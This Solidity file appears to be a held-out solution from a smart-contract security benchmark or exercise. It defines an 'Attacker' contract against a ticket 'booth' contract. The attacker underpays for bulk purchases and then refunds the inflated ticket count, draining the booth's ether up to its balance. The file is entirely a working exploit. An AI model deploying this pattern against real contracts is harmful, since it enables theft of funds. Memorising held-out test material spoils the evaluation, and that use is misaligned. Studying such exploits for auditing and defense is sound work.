// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IBooth {
    function PRICE() external view returns (uint256);
    function buy(uint256 count) external payable;
    function refund(uint256 count) external;
}

/// Held-out variant: overbuy in several smaller batches, refund in one go.
contract Attacker {
    IBooth immutable booth;

    constructor(address t) payable { booth = IBooth(t); }

    function attack() external {
        uint256 p = booth.PRICE();
        for (uint256 i = 0; i < 3; i++) {
            booth.buy{value: p}(8);
        }
        // the seeded float varies per round, so refund only what the booth can pay out
        uint256 n = address(booth).balance / p;
        booth.refund(n > 24 ? 24 : n);
    }

    receive() external payable {}
}
